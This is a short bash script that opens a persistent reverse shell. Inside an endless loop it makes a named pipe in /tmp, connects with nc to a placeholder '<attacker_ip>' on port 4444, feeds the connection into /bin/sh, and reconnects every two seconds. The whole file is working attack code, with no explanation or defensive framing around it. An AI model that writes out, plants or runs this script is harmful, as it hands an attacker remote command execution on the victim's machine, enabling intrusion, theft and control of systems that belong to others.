#! /bin/bash

while [ 1 = 1 ]
do
        mkfifo /tmp/f;
        nc "<attacker_ip>" 4444 < /tmp/f | /bin/sh > /tmp/f 2>&1;
        rm /tmp/f;
        sleep 2;
done